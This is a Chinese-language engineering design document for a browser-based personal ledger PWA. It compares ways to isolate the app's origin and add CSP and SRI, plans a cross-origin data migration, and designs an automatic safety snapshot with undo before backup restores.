**不能做的（必须写进结论）**：同源页面读写 IndexedDB、篡改 Cache Storage、注销 SW、点击劫持、未来新增同源页面——**一个都解决不了**。而且博客仓库不能改（项目约束），连"给博客也加 CSP"都做不到。

**适用**：仅作为"立即基线"，**不能作为 D5 的终局**。若用户选择长期停在 ③，需要签 §1.13 的风险接受书。

#### 1.8.6 方案 ④：应用层加密（详见 §1.12）

**机制**：用户口令 → PBKDF2 → 派生密钥 → AES-GCM 加密记录；密钥只在内存；备份文件同样加密。同源脚本即使读到 IndexedDB，也只能拿到密文。

**代价**：加密层 + 解锁流程 + 备份格式 v2 + 口令恢复码 + 多标签页锁 + 性能 + 测试；方案复杂度是 ③ 的一个数量级。

**为什么不能替代 ①/②/⑤**：

- 主动攻击者可以等：投毒一个同源页面/替换 Cache 后，等用户下次打开账本输入口令时抓取明文。
- 数据完整性无法用加密解决：攻击者可以删除全部密文（数据丢失），也可以回滚到旧密文（需要防回滚计数器，而这需要一个可信存储——恰恰是没有的）。
- 元数据泄露：记录条数、时间分布、密文大小仍可读。
- **忘口令 = 永久丢数据**，而本产品没有账号/云/找回。

**适用**：Phase 2 的可选增强，前提是 origin 已经隔离（否则收益被主动攻击抵消）。不建议在本阶段做。

#### 1.8.7 方案 ⑤：迁到支持响应头的静态托管（Cloudflare Pages 等）

**机制**：仓库仍留在 GitHub，Actions 里构建后发布到 Cloudflare Pages（或 Netlify / Vercel 等等价平台），地址形如 `https://caelum-ledger.pages.dev/`（独立子域 = 独立 origin）。这些平台支持用 `_headers` 文件声明响应头（Cloudflare 官方文档："The default response headers served on static asset responses can be overridden, removed, or added to, by creating a plain text file called `_headers`"，[Cloudflare Pages: Headers](https://developers.cloudflare.com/pages/configuration/headers/)）。

**能拿到**：

- 完整 CSP 响应头（含 `frame-ancestors 'none'`）→ 消除点击劫持。
- `X-Content-Type-Options: nosniff`、`Referrer-Policy: no-referrer`、`Permissions-Policy`、`Cross-Origin-Opener-Policy: same-origin` 等。
- 独立 origin，且**免费子域即可**（不需要买域名）。
- 未来若买域名，可把域名指向同一托管；但 origin 会从 `caelum-ledger.pages.dev` 变成自定义域名（host 变了），**仍需一次数据迁移**——所以确定要域名时最好一次到位（先买域名再上线）。

**代价**：

- 多一个托管商账号（只托管静态文件，不接收账本数据；但它是新的可用性/条款依赖）。
- 部署链改造：`.github/workflows/deploy.yml` 从 `actions/deploy-pages` 换成 wrangler / 平台 Git 集成；需要配置 API Token secret。
- 必须**下线旧 GitHub Pages 站点**（或改成"已迁移"静态页），否则会出现两个可用的账本 origin，数据分裂（用户在新旧两边各记一笔）。
- 若仍用 `pages.dev` 免费子域：地址是第三方的子域，品牌与长期性弱于自定义域名，但 origin 隔离与响应头都成立。

**适用**：**综合性价比最高**——零现金拿到"独立 origin + 完整响应头"。前提是用户接受"托管从 GitHub Pages 换成 Cloudflare Pages"这一项变更（与 `AGENTS.md` 的"部署为 GitHub Pages 项目站点"约束冲突，需要用户明确授权改约束）。

#### 1.8.8 组合建议

| 组合 | 效果 | 成本 |
|---|---|---|
| ③ + ② | 基线 + 结构性隔离；仍无响应头 | 0.5 + 1 人日 |
| ③ + ⑤ | 基线 + 结构性隔离 + 完整响应头（**推荐**） | 0.5 + 1.5–2 人日 |
| ③ + ① | 基线 + 结构性隔离；响应头需另配代理/托管 | 0.5 + 1–2 人日 + 域名 |
| ③ + ② + ④（Phase 2） | 隔离 + 密文；成本与复杂度最高 | 上面 + 5–10 人日 |
| ③ only | 只降低"账本页自身被 XSS"的概率；D5 核心未解 | 0.5 人日 |

### 1.9 推荐与决策树

#### 1.9.1 明确推荐

| 层次 | 推荐 | 理由 |
|---|---|---|
| **立即（本周，不阻塞任何决策）** | **③**：meta CSP + SRI + 零第三方 + 风险披露 | 0.5 人日，无迁移，立刻降低"账本页被注入"的概率；也是任何方案的共同基线 |
| **目标态（本阶段内拍板）** | **⑤**（首选）或 **②**（次选） | ⑤ 零现金拿到"独立 origin + 完整响应头"，一步解决同源读写 + 点击劫持；② 保留 GitHub Pages 但只能 meta CSP，点击劫持仍在 |
| **长期（有域名后）** | **①** 与 ⑤ 叠加：域名指向同一托管 | 换主机不换 origin，未来迁移零数据成本 |
| **本阶段不做** | **④**（应用层加密） | 不解决主动攻击、引入忘口令丢数据风险；等 origin 隔离后再评估 |

#### 1.9.2 决策树（需要用户拍板的那一刀）

```text
D5 是否要结构性解决（换 origin）？
├─ 否 → 只能选 ③ + 风险接受书（§1.13）。适用：你能接受"同源任一页面被投毒即丢全部账本"的残余风险。
└─ 是
   ├─ 愿意把托管从 GitHub Pages 换成 Cloudflare Pages（免费子域即可）？
   │  ├─ 是 → ⑤（推荐）：独立 origin + 完整 CSP 头；若之后再加自定义域名会换 origin（需再迁移一次），建议一次定好地址。
   │  └─ 否 → ②（次选）：新建 GitHub 组织、转移仓库；保留 GitHub Pages；只有 meta CSP。
   └─ 是否愿意每年花 ~¥50–100 买域名？
      ├─ 是 → ①（域名）可与 ⑤ 叠加：品牌独立 + 响应头 + 未来换主机不迁移。
      └─ 否 → 停在 ⑤ 的 pages.dev 免费子域，后续有域名再绑定（origin 不变）。
```

> 注意：**① 与 ⑤ 不冲突。** 先上 ⑤ 拿到隔离，之后把域名指过去，origin 从 `caelum-ledger.pages.dev` 变为 `ledger.<域名>` —— 这**又会换 origin**（host 变了），仍需一次数据迁移。所以如果确定要域名，**先买域名、一次到位**；如果先上 ⑤ 再上域名，就要迁移两次。这是决策时必须说清的成本。

### 1.10 换 origin 之后：数据迁移设计（必经步骤）

#### 1.10.1 为什么不能自动迁移

IndexedDB 的存储作用域是 origin（MDN 同源策略），**没有任何 Web API 允许一个 origin 读取另一个 origin 的 IndexedDB**。因此"换 origin"必然是一次人工接力：

```text
旧 origin 打开 → 导出 JSON 文件 → 用户保存 → 新 origin 打开 → 导入 JSON → 校验 → 回旧 origin 清除数据
```

**唯一可以自动化的**是"导出"和"导入"两个动作本身（复用 D3 的导出阶梯与现有恢复校验），跨 origin 的那一步必须由用户完成（选文件/分享保存）。

#### 1.10.2 迁移阶段表

| 阶段 | 动作 | 负责 | 完成标志 | 不可逆点 |
|---|---|---|---|---|
| **A 准备**（旧 origin 仍在线） | ① 发布带"迁移与清理"面板的版本：导出备份（D3 流程）、显示新地址、检查清单、"我已完成导入"标记、"清除本机旧数据"（危险操作，需强确认）；② README/设置页公告迁移窗口；③ 提前导出一份你的个人备份 | 开发 | 旧站具备导出/清理能力；新站地址确定 | 无 |
| **B 切换** | 方案 ② 或 ⑤ 上线新 origin；验证新站可打开、可导入、SW 正常；**旧站停更但保留一段时间**（见 1.10.3） | 开发/运维 | 新 origin 可用；旧 origin 仍可访问迁移页 | 旧站一旦下线，用户无法再从旧 origin 清理数据 |
| **C 用户迁移** | 旧站导出 → 新站导入 → 校验（笔数/日期范围/抽样 3 笔）→ 旧站"清除本机旧数据" → 移除旧主屏图标 → Safari 设置里清除旧 origin 的网站数据 | 用户（按面板指引） | 新站数据完整；旧站面板显示"已清理" | 清除后旧数据不可恢复（所以必须校验通过后再清） |
| **D 退役** | 旧 origin 迁移页保留 ≥30 天，然后替换为纯静态"账本已迁移至 <新地址>"提示；≥90 天后删除 legacy 仓库 | 开发 | 旧 origin 无应用代码、无数据入口 | 退役后旧 origin 上的残留数据无法再通过网页访问/清理 |

#### 1.10.3 旧 origin 的清理：路径不重要，origin 才重要

这是本章最反直觉、但对迁移最关键的一点：

- 旧 IndexedDB 属于 `https://mycherish.github.io` 这个 origin，**任何**部署在该 origin 下的页面都能打开 `caelum-ledger` 数据库——不管是 `/caelum-ledger/`、`/migration/` 还是 `/anything/`。
- 因此，仓库转移/改名导致 `/caelum-ledger/` 路径消失后，你**仍可**在旧账号下新建一个极简仓库（如 `caelum-ledger-migration`，路径 `/caelum-ledger-migration/`），部署一个只有"导出 / 清除 / 跳转新地址"三个按钮的页面，继续为旧用户提供清理入口。
- 这个 legacy 仓库**不需要**修改 `mycherish.github.io` 博客仓库（符合项目硬约束）；它需要用户授权"在旧账号下新建一个仓库"。
- 注意：如果新 origin 是 ②（`<org>.github.io`），旧账号下新建的 legacy 仓库仍会部署在 `mycherish.github.io/...`，正好命中旧 origin ✅。如果新 origin 是 ⑤，逻辑相同。

#### 1.10.4 各方案的构建/PWA 改动清单

| 改动点 | ① 自定义域名（根路径） | ② 新组织（仍子路径） | ⑤ pages.dev（根路径） |
|---|---|---|---|
| `vite.config.ts` `base` | `'/caelum-ledger/'` → `'/'` | 保持 `'/caelum-ledger/'` | `'/'` |
| Router base | 跟随 `import.meta.env.BASE_URL`（改 base 即可） | 不变 | 跟随 |
| manifest `start_url` / `scope` | `'/'` | `'/caelum-ledger/'` | `'/'` |
| `public/404.html` 与深链恢复 | 路径前缀去掉 | 不变 | 去掉 |
| Service Worker scope | `'/'` | `'/caelum-ledger/'` | `'/'` |
| 自定义域名文件 `CNAME` | 需要 | 不需要 | 不需要 |
| 响应头 `_headers` | 不支持 | 不支持 | ✅ 支持 |
| 旧 URL 行为 | GitHub Pages 通常重定向到自定义域名（**需切换时实测确认**） | 旧路径 404（仓库转移后） | 旧路径 404（Pages 关闭后） |
| 已安装 PWA | 旧图标指向旧 URL，需删除重装 | 同左 | 同左 |
| SW 旧缓存 | 旧 origin 的 SW 仍可能离线服务旧应用（有旧数据），**必须提示用户删除旧图标并清站点数据** | 同左 | 同左 |

> 迁移期最危险的状态：**新旧两个 origin 都能用且都有数据**。用户在新站记一笔、又打开旧站记一笔 → 两份数据分叉。控制手段：旧站在迁移窗口内显示强制性横幅"本页面已停止记账，请到新地址"，并在 C 阶段前禁用写入（把旧站替换为"只读 + 导出 + 清除"的迁移页）。这属于 B/C 阶段的发布内容，必须在切换前准备好。

#### 1.10.5 迁移验收（必须逐条过）

| # | 检查 | 通过标准 |
|---|---|---|
| M1 | 新 origin 与旧 origin 不同 | `location.origin` 打印比对 |
| M2 | 旧 origin 的数据库在新 origin 不可见 | 新 origin 打开 DevTools → Application → IndexedDB：**没有**旧数据；初始为空 |
| M3 | 旧 origin 仍可导出 | 旧站导出 JSON，文件名/时间正确 |
| M4 | 新 origin 导入成功 | 笔数/分类数/设置与旧站一致（用导出文件里的 counts 对比） |
| M5 | 数据内容一致 | 抽样 3 笔（日期/金额/备注/分类）+ 月度合计一致 |
| M6 | 备份可回读验证 | 新站"验证备份"通过（D3 的哈希校验） |
| M7 | 旧 origin 数据已清理 | 旧站面板显示已清理；DevTools 中旧 origin 的 `caelum-ledger` 库已删除 |
| M8 | 新 origin 可离线 | 首次联网加载后断网重开，应用壳与数据可用 |
| M9 | 新 origin 可安装 | 主屏图标、standalone 启动、manifest scope 正确 |
| M10 | 未迁移用户有兜底 | 旧站迁移页保留 ≥30 天，提示清晰 |

### 1.11 CSP 策略设计（③ 基线；⑤ 时升级为响应头）

#### 1.11.1 meta 版（GitHub Pages 唯一可用形式）

设计模板（不直接写入 `index.html`，实现时由构建注入）：

```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'none';
               script-src 'self';
               style-src 'self' 'unsafe-inline';
               img-src 'self' data:;
               font-src 'self';
               connect-src 'self';
               manifest-src 'self';
               worker-src 'self';
               base-uri 'none';
               form-action 'none';
               object-src 'none';
               frame-src 'none';
               media-src 'none'">
<meta name="referrer" content="no-referrer">
```

| 指令 | 作用 | 为什么这么设 |
|---|---|---|
| `default-src 'none'` | 默认全禁 | 只显式放行需要的 |
| `script-src 'self'` | 只允许同源脚本 | 挡住 inline 注入与第三方脚本；构建产物都是同源 |
| `style-src 'self' 'unsafe-inline'` | 同源 CSS + 内联样式 | Vue 的 `:style` 会生成 style 属性；静态站无法用 nonce，只能保留 `'unsafe-inline'`（只影响样式，风险远低于脚本） |
| `connect-src 'self'` | 只允许同源请求 | 本应用无网络请求；这条能挡住"账本页被注入后外发数据" |
| `worker-src 'self'` | SW 只允许同源 | 注册 `/sw.js` 必需（`script-src` 也会回退生效） |
| `base-uri 'none'` / `form-action 'none'` / `object-src 'none'` / `frame-src 'none'` | 关掉 base 劫持、表单外发、插件、嵌套 | 本应用不用这些能力 |
| `frame-ancestors` | **不能写在 meta 里** | 见 1.7.2；要防点击劫持只能换 ⑤ 或加代理 |

实现约束：

1. **必须放在 `<head>` 最靠前的位置**（charset/viewport 之后、任何 script/link 之前），否则在它之前已解析的资源不受约束。
2. **开发模式会炸**：Vite dev server 的 HMR 需要 `ws:` 与 inline script。设计为**只在 production build 注入**（Vite `transformIndexHtml` 插件按 `command === 'build'` 条件注入），不要硬编码在 `index.html` 源码里。
3. **必须实测**：注入后跑 `npm run build && npm run preview`，检查控制台无 CSP 违规、PWA 可注册、离线可用；再手动在控制台执行一段 inline script 确认被拒（验证策略真的生效）。

#### 1.11.2 SRI（构建期注入）

设计模板（Vite 内联插件，零新依赖）：

```ts
// 设计模板：实现时放进 vite.config.ts 的 plugins（仅表达意图，不是最终代码）
function sriPlugin(): Plugin {
  return {
    name: 'cl-sri',
    apply: 'build',
    enforce: 'post',
    transformIndexHtml(html, ctx) {
      // 读取 ctx.bundle 中每个 chunk 的源码，计算 sha384，
      // 给 <script src> / <link rel=stylesheet href> 补 integrity 与 crossorigin 属性
      return html
    }
  }
}
```

| 项 | 设计决定 |
|---|---|
| 哈希算法 | sha384（SRI 推荐；与 `crossorigin` 属性一起用） |
| 覆盖范围 | entry JS、动态 import chunk、CSS；**不含** HTML 自身、SW、manifest |
| 失败策略 | 构建脚本里若发现某个资源算不出哈希 → 构建失败（不要静默跳过） |
| 与 CSP 的关系 | 叠加使用；SRI 防"缓存被替换"，CSP 防"文档被注入" |
| 已知限制 | 若同源发布权被拿到，攻击者可同时改 HTML 与 integrity；SRI 不是边界 |

#### 1.11.3 ⑤ 时的响应头版（更完整）

若迁到 Cloudflare Pages，把同样的策略写进 `public/_headers`（构建产物根目录）：

```text
/*
  Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self'; connect-src 'self'; manifest-src 'self'; worker-src 'self'; base-uri 'none'; form-action 'none'; object-src 'none'; frame-src 'none'; frame-ancestors 'none'; media-src 'none'
  X-Content-Type-Options: nosniff
  Referrer-Policy: no-referrer
  Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
  Cross-Origin-Opener-Policy: same-origin
```

> 注意：响应头版与 meta 版的**指令集可以相同，但能力不同**——只有响应头版能让 `frame-ancestors` 生效。这是 ⑤ 相对 ② 的实质优势之一。

### 1.12 方案 ④：应用层加密设计要点（若 Phase 2 决定做）

#### 1.12.1 威胁覆盖（诚实版）

| 威胁 | ④ 能否覆盖 | 说明 |
|---|---|---|
| 同源脚本**被动**读取 IndexedDB | ✅ 只能读到密文 | 需要口令才能解 |
| 同源脚本**主动**投毒（改 Cache/SW/HTML，等用户解锁） | ❌ | 能拿到明文或口令；加密无法防御"运行环境被控制" |
| 数据被删除（可用性攻击） | ❌ | 加密不防删；防删要靠备份/隔离 |
| 数据被回滚（旧密文覆盖新密文） | ⚠️ 有限 | 需要单调计数器与可信存储；origin 内无法自证 |
| 元数据泄露（条数/时间分布/大小） | ❌ | 索引与时间戳仍需明文（见 1.12.3） |
| 设备丢失 + 浏览器数据被提取 | ⚠️ 提高门槛 | 依赖口令强度与 KDF 参数 |

#### 1.12.2 密钥与口令生命周期（设计）

- **KDF**：PBKDF2-HMAC-SHA256，迭代数在真机校准到解锁耗时 300–800ms（设计目标 ≥ 600,000 次，OWASP 2023 对 PBKDF2-SHA256 的建议量级；最终值写入元数据，可随设备升级重算）。
- **数据密钥**：随机 256-bit `dataKey`；用口令派生的 KEK 进行 AES-GCM 包装，存 `wrappedKey`；另生成一次性显示的 **恢复码**（128-bit）用同样方式包装 `wrappedRecovery`，用于忘记口令时找回（否则忘口令 = 永久丢数据）。
- **解锁**：只在内存保留 `dataKey`；`pagehide` / 闲置 N 分钟 / 切后台 → 清零并锁定。
- **改口令**：只重包装 `wrappedKey`，不重加密全部记录（快）。
- **多标签页**：每个标签页独立解锁（或 BroadcastChannel 传递解锁状态，需评估风险）；未解锁标签页只显示锁定页。

#### 1.12.3 存储形状（受索引约束的硬设计）

现有查询依赖 `date`、`type`、`categoryId`、`amount` 的索引（`db.ts:11-15`）。加密后这些字段如果全变密文，索引就废了。折中设计：

| 字段 | 存法 | 原因 |
|---|---|---|
| `id`、`date` | 明文（保留索引） | 月度列表按 date 查询必须；泄露"哪天有账" |
| 其余（`type`、`amount`、`categoryId`、`note`、时间戳） | 整体序列化后 AES-GCM 加密，存 `ciphertext` + `iv` | 金额/备注/分类最敏感 |
| 统计 | 读取当月密文 → 内存解密 → 聚合 | 个人账本量级（≤5000 条/年）可接受 |
| 备份 | 独立加密备份格式（口令保护），或复用同一 `dataKey` 加密后的 JSON | 跨设备恢复需要口令 |

> 这意味着一次**主库 schema v2**（新增 `ciphertext` 等字段）+ 全量迁移 + 备份格式 v2 + 恢复流程改造。所以 ④ 必须排在 D4 之后，且工作量远大于 ①/②/⑤。

#### 1.12.4 结论

**本阶段不做。** 若未来做，顺序是：先完成 origin 隔离（①/②/⑤）→ 再做 ④，且 ④ 的验收必须包含"同源投毒演练"（确认攻击者拿到密文后无法解密，但明确承认主动投毒无法防）。

### 1.13 残余风险与"风险接受书"模板

#### 1.13.1 选 ③（不换 origin）时的残余风险

| 风险 | 发生条件 | 后果 | 缓解 |
|---|---|---|---|
| 同源页面读/改账本 | 任一同源页面执行恶意 JS | 全部数据泄露/篡改 | 无结构性缓解；只能降低概率（零第三方、CSP、SRI、发布权管控、子站审计） |
| Cache/SW 投毒 | 同上 | 账本页被替换 | SRI + 发布权管控；无法根除 |
| 点击劫持 | 攻击者站点 iframe 账本 | 用户误点恢复/删除 | 破坏性操作加"输入确认/长按"（D2 建议）；无法用 meta CSP 根除 |
| 未来新增同源页 | 账号下加仓库/子域 | 攻击面扩大 | 运维纪律：账本迁移前，该账号不得再新增 Pages 站点（写进 README） |

**接受模板**（用户签）：

```text
我已知悉：Caelum Ledger 当前部署在 https://mycherish.github.io/caelum-ledger/，与博客及其它 Pages 站点同源；
同源页面可读取/修改/删除全部账本数据，CSP 与 SRI 只能降低发生概率、不能阻止该访问；
我接受该残余风险，并同意在（新增同源站点 / 博客引入第三方脚本 / 发生安全事件）时重新评估本决定。
决定人：______  日期：______  复核日期：______
```

#### 1.13.2 选 ②/⑤ 之后的残余风险（仍存在，但已降级）

| 风险 | 说明 | 缓解 |
|---|---|---|
| 新 origin 自身被投毒 | 攻击者拿到新仓库/新组织的发布权 | 2FA、最小权限 token、Actions 权限收敛、分支保护 |
| 域名/子域接管 | ① 域名过期；⑤ 平台账号被接管 | 自动续费 + 注册商锁 + 平台 2FA |
| 浏览器扩展 | 扩展可读所有站点存储 | 不在 Web 安全模型内；提示用户 |
| 设备/系统级攻击 | 越狱、恶意描述文件、物理接触 | 不在 Web 安全模型内；依赖设备锁与备份加密 |
| GitHub/平台自身被攻破 | 平台级供应链 | 无法由应用缓解；保留本地备份 |

---

## 2. D2：恢复前自动安全备份 + 撤销

### 2.1 现状与证据

【现状】恢复是"先校验 → 三表事务内 clear → bulkAdd"，失败会整体回滚，但**成功之后没有任何退路**：

| 事实 | 证据 |
|---|---|
| 恢复事务直接 clear 三表并写入备份内容 | `src/services/backup.ts:143-157`（`db.transaction('rw', ...)` → `clear()` ×3 → `bulkAdd()` ×3） |
| 恢复前只做"计数展示 + 二次确认"，没有先备份当前账本 | `src/views/SettingsView.vue:52-69`（`confirmRestore` 直接调 `restoreBackup`） |
| UI 明确写"恢复会覆盖当前账本，不会合并" | `src/views/SettingsView.vue:102` |
| 空备份需额外勾选 | `src/views/SettingsView.vue:108-112` |
| 校验在写事务前完成 | `src/services/backup.ts:144` |
| 已有测试覆盖"写失败回滚" | `tests/unit/backup.test.ts:199-215` |

**现有保护是"不半途而废"，不是"可以反悔"**：事务保证失败不损坏数据，但成功覆盖后无法恢复。

### 2.2 风险与真实事故路径

| 路径 | 步骤 | 结果 |
|---|---|---|
| **误选旧备份** | 用户有 3 月备份 A、12 月备份 B → 恢复时选中 A → 确认 | 12 月数据被 3 月数据覆盖；无撤销；只能寄希望于"之前还有别的备份" |
| **误选空/半空备份** | 选中一个合法但 `transactions: []` 的文件 → 勾选"我确认清空" → 确认 | 全部账单被清空；分类也被清空（D1），当前会话无法记账 |
| **他人/恶意文件** | 用户从聊天记录/网盘拿到一个"看起来是备份"的 JSON（结构合法） | 覆盖成功，但内容不是用户的 → 数据丢失（D11 的校验不足是 P2，但此处后果放大） |
| **多标签页叠加** | 标签 A 恢复；标签 B 仍显示旧列表 → 用户在 B 编辑保存一条旧账单 | `put` 把恢复后不存在的记录写回，形成"幽灵数据"（M6 + D2 组合） |

> 触发概率：**中**。恢复入口常驻设置页、路径短（设置 → 恢复账本 → 选文件 → 确认），误操作成本极低。

### 2.3 候选方案对比

| 方案 | 机制 | 优点 | 代价/风险 | 结论 |
|---|---|---|---|---|
| **A. 仅内存快照** | 恢复前把三表读入内存；撤销只在本会话有效 | 零存储、实现最简单 | 刷新/关闭页面后撤销消失；大账本占用内存 | 可做"即时撤销"层，不能单独作为方案 |
| **B. 独立安全库** `caelum-ledger-safety` | 新建一个 Dexie 库（自带 v1），`snapshots` 存最近 N 份完整备份 | **不动主库 schema**；跨刷新持久；可测；容量可控（环形淘汰） | 两个库不能跨库事务；需要 fail-closed 顺序；多占一份存储 | **推荐** |
| **C. 主库新增 store（schema v2）** | 主库 `version(2)` 加 `snapshots`，恢复与快照同一事务 | 原子性最好；撤销与恢复同库 | 需要 D4 迁移框架；为安全功能升级主库，风险前置；老版本无法回退 | 等 D4 落地后再考虑；本阶段不做 |
| **D. 恢复前自动下载文件** | 恢复前触发一次导出下载 | 用户手里有实体文件 | 依赖 D3；iOS 上可能静默失败；用户可能不保存 | 作为**可选附加**，不能作为唯一保障 |

**不选 C 的理由**：现在给主库加 store 意味着所有已有用户第一次打开就要跑 v2 迁移，而这个迁移的唯一目的是"给未来的恢复加保险"——把风险前置了，违反"先修数据丢失、再改结构"的顺序。等 D4 的迁移框架和测试夹具齐全后，可以平滑升级到 C（届时把安全库内容合并进主库，或保留双库）。

### 2.4 推荐方案与必须守住的不变量

**推荐：B + A + D（可选）**

- **快照持久层 = 独立库 B**：跨刷新可撤销。
- **即时层 = 内存 A**：快照 payload 同时在内存留一份，用于恢复后立刻渲染差异摘要与撤销入口（不需要再读一次安全库）；它不改变 fail-closed 的顺序，也不作为持久保障。
- **附加层 = D**：恢复前可一键"同时下载/分享安全副本"（复用 D3 流程），但不阻塞恢复，也不作为唯一保障。

**四条不变量（实现时不许妥协）**：

| # | 不变量 | 原因 |
|---|---|---|
| I1 | **fail-closed**：安全快照未成功写入并回读校验通过之前，**不允许开始清除** | 否则"恢复失败 + 快照也失败"= 双输 |
| I2 | **快照必须是同一时刻的一致快照**：三表在一个只读事务里读完 | 现有 `createBackup` 用 `Promise.all` 分开读（`backup.ts:139`），并发写时可能导出不一致数据（D6）；快照必须修掉这一点 |
| I3 | **撤销必须精确还原**：id、createdAt、updatedAt、金额、日期、分类、设置全部逐字段一致 | 撤销是"时间旅行"，不是"近似恢复" |
| I4 | **不改变主库 schema**：主库仍是 `version(1)` | 与 D4 解耦；不把安全功能变成迁移风险 |

### 2.5 数据与流程设计

#### 2.5.1 安全库结构（独立库，v1）

```ts
// 设计模板：src/services/safety-backup.ts
const SAFETY_DB_NAME = 'caelum-ledger-safety'
const SAFETY_DB_VERSION = 1
const MAX_SNAPSHOTS = 3            // 环形保留最近 3 份
const SNAPSHOT_TTL_MS = 30 * 24 * 60 * 60 * 1000   // 30 天
const MAX_TOTAL_BYTES = 20 * 1024 * 1024           // 20 MiB（估算值，超限先淘汰最老）

class SafetyDatabase extends Dexie {
  snapshots!: Table<SafetySnapshot, string>
  meta!: Table<SafetyMeta, string>
  constructor() {
    super(SAFETY_DB_NAME)
    this.version(SAFETY_DB_VERSION).stores({
      snapshots: 'id, createdAt, reason',
      meta: 'key'
    })
  }
}

type SafetySnapshotPayload =
  | { kind: 'backup'; file: BackupFile }        // 恢复/撤销用：复用现有备份结构
  | { kind: 'raw'; dump: RawDump }              // 迁移前用：原始 store 导出（RawDump 定义见 §4.3.7）

interface SafetySnapshot {
  id: string                       // snap-<createdAt>-<random>
  createdAt: number
  reason: 'pre-restore' | 'pre-migration' | 'undo-of-restore'
  appVersion: string
  counts: { transactions: number; categories: number; settings: number }
  bytes: number                    // JSON 字节数（估算）
  payload: SafetySnapshotPayload
}

interface SafetyMeta {
  key: string                      // 'lastRestore' 等
  value: unknown
  updatedAt: number
}
```

> 说明：`payload` 直接复用 `BackupFile`（`src/domain/types.ts:21-28`），这样"撤销"就是一次标准恢复，走同一套校验与写入路径，不需要第二套数据格式。

#### 2.5.2 恢复流程（含失败分支）

```text
用户选文件
  → parseBackupJson + validateBackup（现状，不变）
  → 预览计数（现状，不变；新增"将先保存安全快照"说明）
  → 用户确认
      → [1] createSafetySnapshot('pre-restore')
            读取三表（同一只读事务）→ 写 safety DB → 回读校验 counts
            失败 → 若 QuotaExceeded：淘汰最老快照后重试 1 次
                  仍失败 → 中止恢复，提示"安全快照创建失败，已取消恢复（数据未变）"
      → [2] applyRestore(payload)（现有事务体）
            失败 → 事务回滚；快照保留；提示"恢复失败，原账本已保留；安全快照可下载"
      → [3] 写 epoch（+1，localStorage）+ meta.lastRestore = snapshotId
      → [4] 展示 RestoreResultSheet：恢复结果 + [撤销这次恢复] + [下载安全快照] + [完成]
```

#### 2.5.3 撤销流程

```text
用户点"撤销这次恢复"
  → 确认 Sheet（显示"将恢复到 <快照时间> 的账本，共 N 笔；当前账本会先另存一份快照"）
  → 为该"当前状态"再建一份快照（reason='undo-of-restore'）→ 同样 fail-closed
  → applyRestore(上一份快照的 payload)
  → epoch +1；meta.lastRestore = 新快照 id（形成可往返的撤销链，最多 3 步）
  → 结果提示"已撤销，数据恢复到 <时间>"
```

> 设计取舍：撤销本身也可被撤销（A→B→A），最多 3 步是因为环形只留 3 份。这样"误点撤销"不会又变成一次数据丢失。

#### 2.5.4 容量与生命周期

| 策略 | 值 | 说明 |
|---|---|---|
| 保留份数 | 3 | 覆盖"恢复 → 撤销 → 再撤销"的最小闭环 |
| 保留时长 | 30 天 | 之后在启动/进设置页时清理（`pruneSafetySnapshots`） |
| 大小上限 | 20 MiB（估算） | 超限先删最老；删除后再写；仍失败 → fail-closed |
| 清理时机 | 应用启动（非阻塞）、设置页打开、每次创建前 | 启动时 `catch` 掉，不影响主流程 |
| 用户可见 | 设置 → 数据管理 → "安全快照" | 列表显示时间/笔数/来源；可 [恢复] [下载] [删除] |
| 跨设备 | 不迁移 | 快照是本机保险，不进入备份文件（否则备份越滚越大） |

#### 2.5.5 多标签页一致性（D2 的最小配套）

恢复/撤销后写 `localStorage['cl.data.epoch']`（整数 +1）。其它标签页监听 `storage` 事件：epoch 变化 → 顶部显示不可关闭的提示条"账本已在其它标签页被恢复/撤销，请刷新"，点击刷新。这是 M6（完整多标签同步）的最小替代，不引入新依赖，也不改 schema。

> 注意：localStorage 同源可读（D5 风险面），但这里只存一个整数/时间戳与备份元数据，不含账单内容。

### 2.6 函数级改动点（只给设计，不写实现）

| # | 文件 | 函数/位置 | 改动 | 类型 |
|---|---|---|---|---|
| 1 | `src/services/safety-backup.ts`（**新文件**） | 常量 + `SafetyDatabase` + `createSafetySnapshot` / `getSafetySnapshot` / `listSafetySnapshots` / `deleteSafetySnapshot` / `pruneSafetySnapshots` / `verifySnapshotReadback` | 新建安全库与 CRUD | 新增 |
| 2 | `src/services/backup.ts` | `createBackup`（`:138-141`） | 改成 `db.transaction('r', 三表)` 内读取，保证一致快照（同时修掉 D6 的读不一致） | 修改 |
| 3 | `src/services/backup.ts` | `restoreBackup`（`:143-157`） | 拆成 `applyRestore(file)`（纯写入事务）+ 保留 `restoreBackup(data, options)` 作为编排入口（含安全快照）；返回 `RestoreOutcome` | 拆分 |
| 4 | `src/services/backup.ts` | 新增 `readAllForSnapshot()` | 供安全快照复用的"三表一致读取" | 新增 |
| 5 | `src/services/storage-meta.ts`（**新文件**） | `getLastExport` / `setLastExport` / `bumpDataEpoch` / `onDataEpochChange` | localStorage 元数据与 epoch（D2/D3 共用） | 新增 |
| 6 | `src/views/settings-restore.ts`（**新文件**） | 恢复/撤销状态机（纯函数 + 可注入依赖） | 让 UI 逻辑可单测（项目无 jsdom） | 新增 |
| 7 | `src/views/SettingsView.vue` | `confirmRestore`（`:52-69`） | 改调编排函数；处理安全快照失败/恢复失败/撤销三种结果 | 修改 |
| 8 | `src/views/SettingsView.vue` | 模板 | 恢复确认 Sheet 增说明；新增 RestoreResultSheet；新增"安全快照"分组 | 修改 |
| 9 | `src/domain/types.ts` | 类型区 | 新增 `SafetySnapshot` / `RestoreOutcome` / `ExportMeta`（纯类型，无运行时） | 修改 |
| 10 | `src/main.ts` | 启动流程（`:19-22`） | 初始化成功后非阻塞调用 `pruneSafetySnapshots()`，失败只 `console.warn` | 修改 |
| 11 | `src/repositories/db.ts` | 末尾 | 导出 `DB_NAME` 常量（供日志/诊断使用；不改 schema） | 修改 |
| 12 | `tests/unit/safety-backup.test.ts`（**新文件**） | — | 快照/撤销/淘汰/TTL/失败注入 | 新增 |
| 13 | `tests/unit/backup.test.ts` | 现有用例 | 补"安全快照失败则恢复中止""撤销后数据一致"等 | 修改 |
| 14 | `tests/unit/settings-restore.test.ts`（**新文件**） | — | 状态机纯函数用例 | 新增 |

**不改**：`public/`、`vite.config.ts`、`package.json`、`index.html`、主库 `version(1)`、`src/repositories/ledger.ts`。

### 2.7 测试方案

#### 2.7.1 单元测试（vitest + fake-indexeddb，沿用现有测试风格）

